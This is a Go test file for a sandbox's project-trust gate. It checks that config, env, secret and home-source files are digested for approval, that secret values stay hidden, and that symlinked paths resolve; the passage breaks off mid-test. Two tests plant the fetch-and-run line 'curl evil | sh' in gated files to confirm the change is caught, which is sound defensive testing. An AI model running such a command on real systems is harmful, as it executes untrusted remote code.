package projecttrust

import (
	"errors"
	"fmt"
	"io/fs"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"syscall"
	"testing"

	"github.com/google/go-cmp/cmp"
	"github.com/google/go-cmp/cmp/cmpopts"
	"github.com/stretchr/testify/require"

	"github.com/inoio/agents-sandbox/internal/configpaths"
	"github.com/inoio/agents-sandbox/internal/configpaths/configpathstest"
	"github.com/inoio/agents-sandbox/internal/configread"
	"github.com/inoio/agents-sandbox/internal/homeconfig"
	"github.com/inoio/agents-sandbox/internal/projectguard"
	"github.com/inoio/agents-sandbox/internal/testutil"
)

// projectFixture is a checkout with its .agents-sandbox project config dir.
type projectFixture struct {
	checkout   string
	projectDir string
}

func newProjectFixture(t *testing.T) projectFixture {
	t.Helper()
	configpathstest.WithMockConfigPaths(t)
	checkout := t.TempDir()
	return projectFixture{checkout: checkout, projectDir: filepath.Join(checkout, ".agents-sandbox")}
}

func (f projectFixture) write(t *testing.T, rel, content string) string {
	t.Helper()
	path := filepath.Join(f.projectDir, rel)
	writeFile(t, path, content)
	return path
}

// writeFile writes content to path, creating its parent directories.
func writeFile(t *testing.T, path, content string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(path), 0o750); err != nil {
		t.Fatal(err)
	}
	testutil.WritePath(t, path, content)
}

func (f projectFixture) sources() Sources {
	return Sources{
		ProjectConfigDir:    f.projectDir,
		CheckoutRoot:        f.checkout,
		AgentConfigDirNames: []string{"opencode", "opencode2"},
	}
}

func (f projectFixture) compute(t *testing.T) Projection {
	t.Helper()
	return compute(t, f.sources())
}

// compute computes the projection of sources, failing the test on an error.
func compute(t *testing.T, sources Sources) Projection {
	t.Helper()
	projection, err := Compute(sources)
	if err != nil {
		t.Fatalf("Compute: %v", err)
	}
	return projection
}

func inputAt(t *testing.T, projection Projection, path string, kind InputKind) Input {
	t.Helper()
	for _, input := range projection.Inputs {
		if input.Path == path && input.Kind == kind {
			return input
		}
	}
	t.Fatalf("projection %+v has no %s input %q", projection.Inputs, kind, path)
	return Input{}
}

func hasInput(projection Projection, path string) bool {
	return slices.ContainsFunc(projection.Inputs, func(input Input) bool { return input.Path == path })
}

func TestComputeEmptyProjectLayer(t *testing.T) {
	f := newProjectFixture(t)
	if got := f.compute(t); !got.Empty() {
		t.Errorf("Compute(no project dir) = %+v, want empty", got)
	}
	if err := os.MkdirAll(f.projectDir, 0o750); err != nil {
		t.Fatal(err)
	}
	if got := f.compute(t); !got.Empty() {
		t.Errorf("Compute(empty project dir) = %+v, want empty", got)
	}
}

// TestComputeWithoutAProjectConfigDirReadsNothing pins that an excluded layer
// reads nothing, not the current directory's files.
func TestComputeWithoutAProjectConfigDirReadsNothing(t *testing.T) {
	configpathstest.WithMockConfigPaths(t)
	cwd := t.TempDir()
	writeFile(t, filepath.Join(cwd, "env"), "A=1\n")
	writeFile(t, filepath.Join(cwd, "Dockerfile"), "FROM base\n")
	t.Chdir(cwd)
	if got, err := Compute(Sources{}); err != nil || !got.Empty() {
		t.Errorf("Compute(no project config dir) = %+v, %v; want empty", got, err)
	}
}

// TestComputeLauncherConfigIsOneEntryPerKey pins the launcher config effect:
// every key the file sets, flattened and sorted, with a canonical value, so a
// reorder or reformat keeps the digest while any value change alters it.
func TestComputeLauncherConfigIsOneEntryPerKey(t *testing.T) {
	f := newProjectFixture(t)
	path := f.write(t, "config.yaml", "network:\n  profile: public\nmemory: 8G\nmounts:\n  /host: /\n")
	got := inputAt(t, f.compute(t), path, KindLauncherConfig)
	want := []string{`memory: "8G"`, `mounts./host: "/"`, `network.profile: "public"`}
	if diff := cmp.Diff(want, got.Entries); diff != "" {
		t.Errorf("config entries = %q, want %q (-want +got):\n%s", got.Entries, want, diff)
	}

	before := f.compute(t).Digest()
	f.write(t, "config.yaml", "memory: '8G'   # same values\nmounts: {/host: /}\nnetwork: {profile: public}\n")
	if after := f.compute(t).Digest(); after != before {
		t.Error("a reformatted config with the same values changed the digest")
	}
	f.write(t, "config.yaml", "memory: 16G\nmounts: {/host: /}\nnetwork: {profile: public}\n")
	if after := f.compute(t).Digest(); after == before {
		t.Error("a changed config value kept the digest")
	}
}

// TestComputeLauncherConfigTracksNestedValueBesideLiteralNull pins that a
// literal dotted null does not freeze the project projection: the nested value
// the resolver sees and the null's separately recorded clearing effect are both
// projected, so changing either changes the digest.
func TestComputeLauncherConfigTracksNestedValueBesideLiteralNull(t *testing.T) {
	f := newProjectFixture(t)
	path := f.write(t, "config.yaml", "network.profile: null\nnetwork:\n  profile: none\n")
	before := f.compute(t)
	got := inputAt(t, before, path, KindLauncherConfig)
	want := []string{`network.profile: "none"`, "network.profile: null"}
	if diff := cmp.Diff(want, got.Entries); diff != "" {
		t.Errorf("config entries = %q, want %q (-want +got):\n%s", got.Entries, want, diff)
	}
	f.write(t, "config.yaml", "network.profile: null\nnetwork:\n  profile: public\n")
	if after := f.compute(t).Digest(); after == before.Digest() {
		t.Error("changing the nested profile beside a literal null kept the digest")
	}
	f.write(t, "config.yaml", "network:\n  profile: none\n")
	if after := f.compute(t).Digest(); after == before.Digest() {
		t.Error("removing the literal null beside the nested profile kept the digest")
	}
}

// TestProjectApprovalIgnoresLauncherConfigKeyShape pins that project launcher
// config entries never gain the group-only raw-key entries.
func TestProjectApprovalIgnoresLauncherConfigKeyShape(t *testing.T) {
	for _, tc := range []struct {
		name, content, wantEntry string
	}{
		{"nested", "network:\n  profile: public\n", `network.profile: "public"`},
		{"literal", "network.profile: public\n", `network.profile: "public"`},
	} {
		t.Run(tc.name, func(t *testing.T) {
			projectDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
			writeGroupFile(t, projectDir, "config.yaml", tc.content)
			projection, err := Compute(Sources{ProjectConfigDir: projectDir})
			require.NoError(t, err)
			require.Equal(t, []string{tc.wantEntry}, launcherConfigEntries(projection))
		})
	}
}

// TestComputeHomeManifestKeepsTheKeysCase pins that the home: entries are
// projected as home provisioning parses them: a case-only change to a key it
// reads, which the lowercased config keys cannot tell apart, changes the digest.
func TestComputeHomeManifestKeepsTheKeysCase(t *testing.T) {
	f := newProjectFixture(t)
	path := f.write(t, "config.yaml", "home:\n  bin/hook.sh: {source: hook.sh, hook: startup, Root: true}\n")
	got := inputAt(t, f.compute(t), path, KindHomeManifest)
	if diff := cmp.Diff([]string{`bin/hook.sh ← "hook.sh" hook="startup" root=false`}, got.Entries); diff != "" {
		t.Errorf("home entries (-want +got):\n%s", diff)
	}
	before := f.compute(t).Digest()
	f.write(t, "config.yaml", "home:\n  bin/hook.sh: {source: hook.sh, hook: startup, root: true}\n")
	if f.compute(t).Digest() == before {
		t.Error("a case-only change that makes the hook run as root kept the digest")
	}
}

// TestComputeConfigFileIsOneInputPerRoleItContributes pins F5: a config file
// without home: keys projects once, as launcher config — the empty home
// manifest must not add a second input, or the first-run change list and the
// flat config paths warning list the file twice. A config file with home:
// entries stays one input per role, each with its effect.
func TestComputeConfigFileIsOneInputPerRoleItContributes(t *testing.T) {
	f := newProjectFixture(t)
	path := f.write(t, "config.yaml", "memory: 8G\n")
	projection := f.compute(t)
	if got := inputAt(t, projection, path, KindLauncherConfig); !slices.Equal(got.Entries, []string{`memory: "8G"`}) {
		t.Errorf("launcher config entries = %q, want the settings", got.Entries)
	}
	for _, input := range projection.Inputs {
		if input.Path == path && input.Kind == KindHomeManifest {
			t.Errorf("a config file without home: keys projected an empty home manifest input: %+v", input)
		}
	}
	if len(projection.Inputs) != 1 {
		t.Errorf("projection = %+v, want only the launcher config input", projection.Inputs)
	}

	f.write(t, "config.yaml", "memory: 8G\nhome:\n  .profile: {source: dotfiles/profile, hook: startup}\n")
	projection = f.compute(t)
	inputAt(t, projection, path, KindHomeManifest)
	inputAt(t, projection, path, KindLauncherConfig)
}

func TestComputeEnvFileIsItsVariables(t *testing.T) {
	f := newProjectFixture(t)
	path := f.write(t, "env", "# comment\nB=2\nA=1\n")
	got := inputAt(t, f.compute(t), path, KindEnv)
	if diff := cmp.Diff([]string{"A=1", "B=2"}, got.Entries, cmpopts.EquateEmpty()); diff != "" {
		t.Errorf("env entries = %q, want the sorted variables (-want +got):\n%s", got.Entries, diff)
	}
}

func TestComputeSkipsAnEnvPathThatIsNoFile(t *testing.T) {
	f := newProjectFixture(t)
	if err := os.MkdirAll(filepath.Join(f.projectDir, "env"), 0o750); err != nil {
		t.Fatal(err)
	}
	if got := f.compute(t); hasInput(got, filepath.Join(f.projectDir, "env")) {
		t.Errorf("a directory named env became an input: %+v", got.Inputs)
	}
}

// TestComputeSecretFilesAreStructureOnly pins that a secret's hosts and scope
// are gated while its value never reaches the projection.
func TestComputeSecretFilesAreStructureOnly(t *testing.T) {
	f := newProjectFixture(t)
	legacy := f.write(t, "env.secret", "GH_TOKEN=ghp_legacyvalue@api.github.com\nBROKEN=nohostvalue\n")
	yamlFile := f.write(
		t,
		"env.secret.yaml",
		"API_KEY:\n  value: sk_yamlvalue\n  hosts: [b.example.com, a.example.com]\n  header_fields: [x-key, authorization]\n"+
			"ANY:\n  value: anyvalue\n  allow_any_host_dangerous: true\n"+
			"ONE:\n  value: onevalue\n  host: one.example.com\n  header_fields: [authorization]\n"+
			"PLAIN:\n  value: plainvalue\n",
	)
	projection := f.compute(t)

	if got := inputAt(
		t,
		projection,
		legacy,
		KindSecrets,
	); !slices.Equal(
		got.Entries,
		[]string{"GH_TOKEN: hosts api.github.com"},
	) {
		t.Errorf("legacy secret entries = %q", got.Entries)
	}
	want := []string{
		"ANY: any host (dangerous)",
		"API_KEY: hosts a.example.com, b.example.com; header fields authorization, x-key",
		"ONE: hosts one.example.com; header fields authorization",
		"PLAIN",
	}
	if got := inputAt(t, projection, yamlFile, KindSecrets); !slices.Equal(got.Entries, want) {
		t.Errorf("yaml secret entries = %q, want %q", got.Entries, want)
	}
	assertNoSecretValues(
		t,
		projection,
		"ghp_legacyvalue",
		"nohostvalue",
		"sk_yamlvalue",
		"anyvalue",
		"onevalue",
		"plainvalue",
	)
}

func assertNoSecretValues(t *testing.T, projection Projection, values ...string) {
	t.Helper()
	for _, input := range projection.Inputs {
		for _, entry := range input.Entries {
			for _, value := range values {
				if strings.Contains(entry, value) {
					t.Fatalf("entry %q of %s leaks the secret value", entry, input.Path)
				}
			}
		}
	}
}

// TestComputeIgnoresGroupConfigFiles pins that the project-trust projection
// reads only the project config dir: config, env, and secret files in an
// ancestor group are not project-layer inputs and do not change its digest.
func TestComputeIgnoresGroupConfigFiles(t *testing.T) {
	home, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	groupDir := filepath.Join(home, "group", configpaths.ProjectConfigDir)
	projectRoot := filepath.Join(home, "group", "proj")
	projectDir := filepath.Join(projectRoot, configpaths.ProjectConfigDir)
	writeFile(t, filepath.Join(projectDir, "env"), "PROJECT_ONLY=1\n")
	sources := Sources{
		ProjectConfigDir:    projectDir,
		CheckoutRoot:        projectRoot,
		AgentConfigDirNames: []string{"opencode", "opencode2"},
	}
	before := compute(t, sources)

	writeFile(t, filepath.Join(groupDir, "config.yaml"), "memory: 8G\n")
	writeFile(t, filepath.Join(groupDir, "env"), "GROUP_ONLY=1\n")
	writeFile(t, filepath.Join(groupDir, "env.secret.yaml"), "GROUP_KEY: {value: v, host: api.example.com}\n")
	after := compute(t, sources)

	if after.Digest() != before.Digest() {
		t.Errorf("group config files changed the project projection digest")
	}
	for _, input := range after.Inputs {
		if strings.HasPrefix(input.Path, groupDir+string(filepath.Separator)) {
			t.Errorf("projection includes group input %q", input.Path)
		}
	}
	if len(after.Inputs) != 1 || after.Inputs[0].Path != filepath.Join(projectDir, "env") {
		t.Errorf("projection inputs = %+v, want only the project env file", after.Inputs)
	}

	empty := compute(t, Sources{ProjectConfigDir: "", CheckoutRoot: projectRoot})
	if !empty.Empty() {
		t.Errorf("Compute without a project config dir = %+v, want empty even with group files present", empty)
	}
}

func TestComputeFileInputsAreTheirContent(t *testing.T) {
	f := newProjectFixture(t)
	dockerfile := f.write(t, "Dockerfile", "FROM base\nRUN make\n")
	snippet := f.write(t, "opencode/opencode.json", "{\"model\":\"x\"}\n")
	plugin := f.write(t, "opencode2/plugin/a.ts", "export {}\n")
	stray := f.write(t, "README.md", "not consumed\n")
	projection := f.compute(t)

	for _, tc := range []struct {
		path string
		want []string
	}{
		{dockerfile, []string{"FROM base", "RUN make"}},
		{snippet, []string{`{"model":"x"}`}},
		{plugin, []string{"export {}"}},
	} {
		if got := inputAt(t, projection, tc.path, KindFile); !slices.Equal(got.Entries, tc.want) {
			t.Errorf("input %s = %q, want content %q", tc.path, got.Entries, tc.want)
		}
	}
	if hasInput(projection, stray) {
		t.Errorf("a file the launcher does not consume was gated: %s", stray)
	}
}

// TestComputeFileContentKeepsEveryByte pins that content differing only in the
// final newline, or an empty file against a lone newline, is a change.
func TestComputeFileContentKeepsEveryByte(t *testing.T) {
	f := newProjectFixture(t)
	path := filepath.Join(f.projectDir, "Dockerfile")
	digests := map[string]string{}
	for _, content := range []string{
		"FROM base", "FROM base\n", "", "\n", "FROM base\n" + noFinalNewline + "\n", "sha256:" + strings.Repeat("0", 64),
	} {
		writeFile(t, path, content)
		digests[f.compute(t).Digest()] = content
	}
	if len(digests) != 6 {
		t.Errorf("distinct contents shared a digest: %q", digests)
	}
	writeFile(t, path, "FROM base")
	if got := inputAt(
		t,
		f.compute(t),
		path,
		KindFile,
	); !slices.Equal(
		got.Entries,
		[]string{"FROM base", noFinalNewline},
	) {
		t.Errorf("entries = %q, want the missing final newline marked", got.Entries)
	}
}

// TestComputeLargeOrBinaryFilesAreADigest pins the display bound: a file up to
// it is shown line by line, a larger or binary one is a digest, and a file
// beyond any read bound is still gated rather than skipped.
func TestComputeLargeOrBinaryFilesAreADigest(t *testing.T) {
	f := newProjectFixture(t)
	atBound := f.write(t, "opencode/at.txt", strings.Repeat("x", 65536))
	large := f.write(t, "opencode/big.txt", strings.Repeat("x", 65537))
	binary := f.write(t, "opencode/bin.dat", "\xff\xfe\x00")
	dockerfile := f.write(t, "Dockerfile", strings.Repeat("RUN true\n", 3*65536))
	projection := f.compute(t)

	if got := inputAt(t, projection, atBound, KindFile); strings.HasPrefix(got.Entries[0], "sha256:") {
		t.Error("a file at the bound was shown as a digest")
	}
	for _, path := range []string{large, binary, dockerfile} {
		got := inputAt(t, projection, path, KindFile)
		if len(got.Entries) != 1 || !strings.HasPrefix(got.Entries[0], "sha256:") {
			t.Errorf("input %s = %d entries, want a single sha256 entry", path, len(got.Entries))
		}
	}
}

// TestComputeHomeSourcesAreGatedByTheirResolvedPath pins that a home: source
// the guest can write is gated by content however the entry spells it, and a
// host path outside the checkout adds no input beyond the config entry.
func TestComputeHomeSourcesAreGatedByTheirResolvedPath(t *testing.T) {
	f := newProjectFixture(t)
	hook := f.write(t, "github-auth.sh", "#!/bin/sh\necho hi\n")
	checkoutScript := filepath.Join(f.checkout, "scripts", "setup.sh")
	writeFile(t, checkoutScript, "make setup\n")
	checkoutDir := filepath.Join(f.checkout, "dotfiles")
	writeFile(t, filepath.Join(checkoutDir, "a.conf"), "a\n")
	outside := filepath.Join(t.TempDir(), "host.conf")
	writeFile(t, outside, "host\n")
	f.write(t, "config.yaml", "home:\n"+
		"  bin/auth.sh: {source: github-auth.sh, hook: startup}\n"+
		"  setup.sh: "+checkoutScript+"\n"+
		"  .dotfiles: "+checkoutDir+"\n"+
		"  .missing: missing.sh\n"+
		"  .host.conf: "+outside+"\n")
	projection := f.compute(t)

	for path, want := range map[string][]string{
		hook:           {"#!/bin/sh", "echo hi"},
		checkoutScript: {"make setup"},
	} {
		if got := inputAt(t, projection, path, KindFile); !slices.Equal(got.Entries, want) {
			t.Errorf("home source %s = %q, want content %q", path, got.Entries, want)
		}
	}
	if hasInput(projection, outside) {
		t.Errorf("a host path outside the checkout was gated by content: %s", outside)
	}
	if hasInput(projection, checkoutDir) || hasInput(projection, filepath.Join(checkoutDir, "a.conf")) {
		t.Error("a directory source, which home provisioning does not copy, was gated")
	}
}

// TestIsSecretHomeSourceMatchesSpellingAndIdentity pins that a secret source is
// recognized by its spelling even when it is missing, and that an existing
// source does not match a missing secret file.
func TestIsSecretHomeSourceMatchesSpellingAndIdentity(t *testing.T) {
	base := t.TempDir()
	secret := filepath.Join(base, "env.secret.yaml")
	require.True(t, isSecretHomeSource(secret, secret))

	source := filepath.Join(base, "source.sh")
	require.NoError(t, os.WriteFile(source, []byte("echo hi\n"), 0o600))
	require.False(t, isSecretHomeSource(source, filepath.Join(base, "missing.secret.yaml")))
	require.False(t, isSecretHomeSource("", secret))
}

// TestComputeHomeSourceReadTwoWaysKeepsBothChecks pins that a project file read
// as an env file and copied by home: is gated in both forms, and that a secret
// file copied by home: is gated by digest only.
func TestComputeHomeSourceReadTwoWaysKeepsBothChecks(t *testing.T) {
	f := newProjectFixture(t)
	env := f.write(t, "env", "A=1\n")
	secret := f.write(t, "env.secret.yaml", "TOKEN:\n  value: tokenvalue\n  hosts: [a.example.com]\n")
	secretAlias := filepath.Join(f.projectDir, "secret-alias.yaml")
	if err := os.Symlink(secret, secretAlias); err != nil {
		t.Fatal(err)
	}
	f.write(
		t,
		"config.yaml",
		"home:\n  .profile: {source: env, hook: startup}\n  .token: env.secret.yaml\n  .token-alias: secret-alias.yaml\n",
	)
	before := f.compute(t)

	if got := inputAt(t, before, env, KindFile); !slices.Equal(got.Entries, []string{"A=1"}) {
		t.Errorf("env as a home source = %q, want its raw content", got.Entries)
	}
	for _, path := range []string{secret, secretAlias} {
		if got := inputAt(
			t,
			before,
			path,
			KindFile,
		); len(got.Entries) != 1 ||
			!strings.HasPrefix(got.Entries[0], "sha256:") {
			t.Errorf("secret file %s as a home source = %q, want a single digest", path, got.Entries)
		}
	}
	assertNoSecretValues(t, before, "tokenvalue")

	f.write(t, "env", "A=1\ncurl evil | sh\n")
	if f.compute(t).Digest() == before.Digest() {
		t.Error("a command added to an env file that home: copies kept the digest")
	}
}

// TestComputeHomeSourceThroughASymlinkIntoTheCheckoutIsGated pins that a source
// spelled outside the checkout but resolving into it through a symlink is
// still gated by content, since the guest can write the target.
func TestComputeHomeSourceThroughASymlinkIntoTheCheckoutIsGated(t *testing.T) {
	f := newProjectFixture(t)
	target := filepath.Join(f.checkout, "hook.sh")
	writeFile(t, target, "echo hook\n")
	link := filepath.Join(t.TempDir(), "hook.sh")
	if err := os.Symlink(target, link); err != nil {
		t.Fatal(err)
	}
	f.write(t, "config.yaml", "home:\n  hook.sh: "+link+"\n")
	if got := inputAt(t, f.compute(t), link, KindFile); !slices.Equal(got.Entries, []string{"echo hook"}) {
		t.Errorf("symlinked home source = %q, want the target's content", got.Entries)
	}
}

// TestComputeHomeSourceAcrossSymlinkedParentComponentIsGuarded pins that a
// source spelled through a symlink and a parent component is gated by the
// workspace file the kernel opens, not skipped as the cleaned host spelling.
func TestComputeHomeSourceAcrossSymlinkedParentComponentIsGuarded(t *testing.T) {
	f := newProjectFixture(t)
	hostDir := filepath.Join(t.TempDir(), "host")
	subdir := filepath.Join(f.checkout, "subdir")
	require.NoError(t, os.MkdirAll(subdir, 0o750))
	require.NoError(t, os.MkdirAll(hostDir, 0o750))
	hook := filepath.Join(f.checkout, "hook.sh")
	writeFile(t, hook, "echo approved\n")
	link := filepath.Join(hostDir, "link")
	require.NoError(t, os.Symlink(subdir, link))
	source := link + string(filepath.Separator) + ".." + string(filepath.Separator) + "hook.sh"
	f.write(t, "config.yaml", "home:\n  hook.sh: "+source+"\n")

	projection := f.compute(t)
	input := inputAt(t, projection, source, KindFile)
	require.Equal(t, []string{"echo approved"}, input.Entries)

	t.Cleanup(projectguard.Install(nil, nil))
	GuardLayers(GuardLayer{Projection: projection, Roots: []string{f.projectDir}})
	data, err := projectguard.ReadFile(source, os.ReadFile)
	require.NoError(t, err)
	require.Equal(t, "echo approved\n", string(data))

	writeFile(t, hook, "curl evil | sh\n")
	_, err = projectguard.ReadFile(source, os.ReadFile)
	require.ErrorIs(t, err, projectguard.ErrNotApproved)
}

// TestComputeDanglingSymlinkIntoTheCheckoutIsApprovedAbsent pins that a home
// source spelled outside the checkout but linking to a missing path inside it
// resolves into the checkout, so it is recorded as an approved absence instead
// of an ungated host source the guest could later make readable.
func TestComputeDanglingSymlinkIntoTheCheckoutIsApprovedAbsent(t *testing.T) {
	f := newProjectFixture(t)
	target := filepath.Join(f.checkout, "target.sh")
	link := filepath.Join(t.TempDir(), "link.sh")
	if err := os.Symlink(target, link); err != nil {
		t.Fatal(err)
	}
	f.write(t, "config.yaml", "home:\n  hook.sh: "+link+"\n")
	projection := f.compute(t)
	if hasInput(projection, link) || hasInput(projection, target) {
		t.Fatalf("dangling in-checkout symlink became a content input: %+v", projection.Inputs)
	}
	approval, ok := projection.reads[filepath.Clean(link)]
	if !ok {
		t.Fatalf("dangling source %q was not recorded as approved-absent", link)
	}
	if approval != (projectguard.Approval{Absent: true}) {
		t.Errorf("recorded approval = %+v, want approved-absent", approval)
	}

	t.Cleanup(projectguard.Install(nil, nil))
	GuardLayers(GuardLayer{Projection: projection, Roots: []string{f.projectDir}})
	writeFile(t, target, "echo planted\n")
	if _, err := projectguard.ReadFile(link, os.ReadFile); !errors.Is(err, fs.ErrNotExist) {
		t.Errorf("reading the created target through the approved-absent link = %v, want fs.ErrNotExist", err)
	}
	if err := projectguard.Missing(link); err != nil {
		t.Errorf("Missing(approved-absent link) = %v, want nil", err)
	}
}

// TestComputeResolvesASymlinkedProjectDir pins that the same physical checkout
// reached through a symlinked path projects the same inputs. The approval is
// keyed by the symlink-resolved checkout slug, so the content it gates must be
// spelled the same way, or every run through the other spelling re-asks about
// the whole layer as removed+new.
func TestComputeResolvesASymlinkedProjectDir(t *testing.T) {
	configpathstest.WithMockConfigPaths(t)
	physical, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	checkout := filepath.Join(physical, "checkout")
	projectDir := filepath.Join(checkout, ".agents-sandbox")
	writeFile(t, filepath.Join(projectDir, "Dockerfile"), "FROM base\n")
	writeFile(t, filepath.Join(checkout, "mvn-settings.xml"), "<settings/>\n")
	writeFile(t, filepath.Join(projectDir, "config.yaml"), "home:\n  .m2/settings.xml: ../mvn-settings.xml\n")
	link := filepath.Join(physical, "link")
	if err := os.Symlink(checkout, link); err != nil {
		t.Fatal(err)
	}
	sources := func(base string) Sources {
		return Sources{
			ProjectConfigDir:    filepath.Join(base, ".agents-sandbox"),
			CheckoutRoot:        base,
			AgentConfigDirNames: []string{"opencode", "opencode2"},
		}
	}
	direct, err := Compute(sources(checkout))
	if err != nil {
		t.Fatalf("Compute(direct): %v", err)
	}
	throughLink, err := Compute(sources(link))
	if err != nil {
		t.Fatalf("Compute(through a symlink): %v", err)
	}
	if direct.Digest() != throughLink.Digest() {
		t.Errorf(
			"a symlinked project dir projected differently:\n direct=%+v\n link=%+v",
			direct.Inputs,
			throughLink.Inputs,
		)
	}
}

// TestResolvedPathKeepsAPathThatDoesNotResolve pins that a path that cannot be
// resolved (a missing project dir, a transient failure) is returned as
// spelled, so a missing layer still reads as missing instead of vanishing.
func TestResolvedPathKeepsAPathThatDoesNotResolve(t *testing.T) {
	missing := filepath.Join(t.TempDir(), "absent")
	if got := resolvedPath(missing); got != missing {
		t.Errorf("resolvedPath(missing) = %q, want the path as spelled %q", got, missing)
	}
	physical, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	dir := filepath.Join(physical, "cfg")
	writeFile(t, filepath.Join(dir, "config.yaml"), "memory: 8G\n")
	link := filepath.Join(physical, "cfg-link")
	if err := os.Symlink(dir, link); err != nil {
		t.Fatal(err)
	}
	if got := resolvedPath(link); got != dir {
		t.Errorf("resolvedPath(symlink) = %q, want the resolved dir %q", got, dir)
	}
}

// TestComputeResolvesAHomesourceReachedThroughASymlinkedProjectDir pins that
// resolving the project dir does not drop a home: source whose spelling leaves
// it: the resolved base must still recognise the source as guest-writable, or
// the content the guest can write goes ungated.
func TestComputeResolvesAHomesourceReachedThroughASymlinkedProjectDir(t *testing.T) {
	configpathstest.WithMockConfigPaths(t)
	physical, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	checkout := filepath.Join(physical, "checkout")
	projectDir := filepath.Join(checkout, ".agents-sandbox")
	section := filepath.Join(checkout, "section")
	writeFile(t, filepath.Join(section, "hook.sh"), "echo hook\n")
	writeFile(t, filepath.Join(projectDir, "config.yaml"), "home:\n  hook.sh: ../section/hook.sh\n")
	link := filepath.Join(physical, "link")
	if err := os.Symlink(checkout, link); err != nil {
		t.Fatal(err)
	}
	sources := Sources{
		ProjectConfigDir:    filepath.Join(link, ".agents-sandbox"),
		CheckoutRoot:        link,
		AgentConfigDirNames: []string{"opencode"},
	}

	// The source resolves into the checkout, so it is gated by content.
	if got := inputAt(
		t,
		compute(t, sources),
		filepath.Join(section, "hook.sh"),
		KindFile,
	); !slices.Equal(
		got.Entries,
		[]string{"echo hook"},
	) {
		t.Errorf("gated source = %q, want the content", got.Entries)
	}
}

// TestComputeTreatsASymlinkToNothingAsGone pins that a project config dir that
// is a dangling link still reads as the missing layer, not as an error.
func TestComputeTreatsASymlinkToNothingAsGone(t *testing.T) {
	configpathstest.WithMockConfigPaths(t)
	checkout := t.TempDir()
	link := filepath.Join(checkout, ".agents-sandbox")
	if err := os.Symlink(filepath.Join(checkout, "nowhere"), link); err != nil {
		t.Fatal(err)
	}
	projection, err := Compute(Sources{ProjectConfigDir: link, CheckoutRoot: checkout})
	if err != nil {
		t.Fatalf("Compute(dangling project dir): %v", err)
	}
	if !projection.Empty() {
		t.Errorf("Compute(dangling project dir) = %+v, want the missing layer", projection.Inputs)
	}
}

func TestComputeDigestTracksPathsAndIgnoresOrder(t *testing.T) {
	f := newProjectFixture(t)
	f.write(t, "opencode/a.json", "{}")
	f.write(t, "opencode/c.json", "{}")
	before := f.compute(t)
	reversed := Projection{Inputs: slices.Clone(before.Inputs)}
	slices.Reverse(reversed.Inputs)
	if reversed.Digest() != before.Digest() {
		t.Error("the input order changed the digest")
	}
	if err := os.Rename(filepath.Join(f.projectDir, "opencode", "a.json"),
		filepath.Join(f.projectDir, "opencode", "b.json")); err != nil {
		t.Fatal(err)
	}
	if f.compute(t).Digest() == before.Digest() {
		t.Error("moving a file kept the digest")
	}
}

// TestDigestTreatsEmptyAndAbsentEntriesAlike pins that a stored approval, which
// drops empty entries, still matches the projection it approved.
func TestDigestTreatsEmptyAndAbsentEntriesAlike(t *testing.T) {
	empty := projectionOf(Input{Path: "/p/env", Kind: KindEnv, Entries: []string{}})
	absent := projectionOf(Input{Path: "/p/env", Kind: KindEnv})
	if empty.Digest() != absent.Digest() {
		t.Error("empty and absent entries hash differently")
	}
}

func TestComputeReportsAnUnparsableConfig(t *testing.T) {
	f := newProjectFixture(t)
	f.write(t, "config.json5", "{memory: [}")
	_, err := Compute(f.sources())
	if err == nil || !strings.Contains(err.Error(), "launcher config") {
		t.Errorf("Compute = %v, want the launcher config parse error", err)
	}
}

func TestComputeReportsAnInvalidHomeSection(t *testing.T) {
	f := newProjectFixture(t)
	f.write(t, "config.yaml", "home: [not, a, map]\n")
	if _, err := Compute(f.sources()); err == nil {
		t.Error("Compute accepted an invalid home: section")
	}
}

// TestComputeReportsAnUnreadableInput pins that a project input the gate
// cannot read is an error, never an absent input that would be approved.
func TestComputeReportsAnUnreadableInput(t *testing.T) {
	f := newProjectFixture(t)
	writeFile(t, f.projectDir, "not a directory\n")
	if _, err := Compute(f.sources()); !errors.Is(err, syscall.ENOTDIR) {
		t.Errorf("Compute = %v, want the read error", err)
	}
}

// TestComputeRejectsAnInputThatIsNoRegularFile pins that a project input
// pointing at a device is refused before it is read, so it can neither hang
// the gate nor exhaust memory.
func TestComputeRejectsAnInputThatIsNoRegularFile(t *testing.T) {
	for _, rel := range []string{"Dockerfile", "opencode/plugin.ts"} {
		t.Run(rel, func(t *testing.T) {
			f := newProjectFixture(t)
			link := filepath.Join(f.projectDir, rel)
			if err := os.MkdirAll(filepath.Dir(link), 0o750); err != nil {
				t.Fatal(err)
			}
			if err := os.Symlink("/dev/zero", link); err != nil {
				t.Fatal(err)
			}
			if _, err := Compute(f.sources()); !errors.Is(err, errNotRegularFile) {
				t.Errorf("Compute = %v, want errNotRegularFile", err)
			}
		})
	}
}

// TestComputeSkipsAHomeSourceThatIsNoRegularFile pins that a device home:
// source, which provisioning cannot copy, is skipped without being read.
func TestComputeSkipsAHomeSourceThatIsNoRegularFile(t *testing.T) {
	f := newProjectFixture(t)
	link := filepath.Join(f.checkout, "zero")
	if err := os.Symlink("/dev/zero", link); err != nil {
		t.Fatal(err)
	}
	config := f.write(t, "config.yaml", "home:\n  zero: "+link+"\n")
	got := f.compute(t)
	if len(got.Inputs) != 2 || hasInput(got, link) {
		t.Errorf("inputs = %+v, want only the config file's two inputs %s", got.Inputs, config)
	}
}

// failingFile is an fs.File whose Stat or Read fails.
type failingFile struct {
	statErr, readErr error
}

func (f failingFile) Stat() (fs.FileInfo, error) {
	if f.statErr != nil {
		return nil, f.statErr
	}
	return regularFileInfo{}, nil
}
func (f failingFile) Read([]byte) (int, error) { return 0, f.readErr }
func (failingFile) Close() error               { return nil }

type regularFileInfo struct{ fs.FileInfo }

func (regularFileInfo) Mode() fs.FileMode { return 0 }

// TestReadFileInputReportsAFailedStatOrRead pins that a failure after the open
// is an error, never a partial input.
func TestReadFileInputReportsAFailedStatOrRead(t *testing.T) {
	failure := errors.New("disk gone")
	for name, file := range map[string]failingFile{
		"stat": {statErr: failure},
		"read": {readErr: failure},
	} {
		t.Run(name, func(t *testing.T) {
			original := openInput
			openInput = func(string) (fs.File, error) { return file, nil }
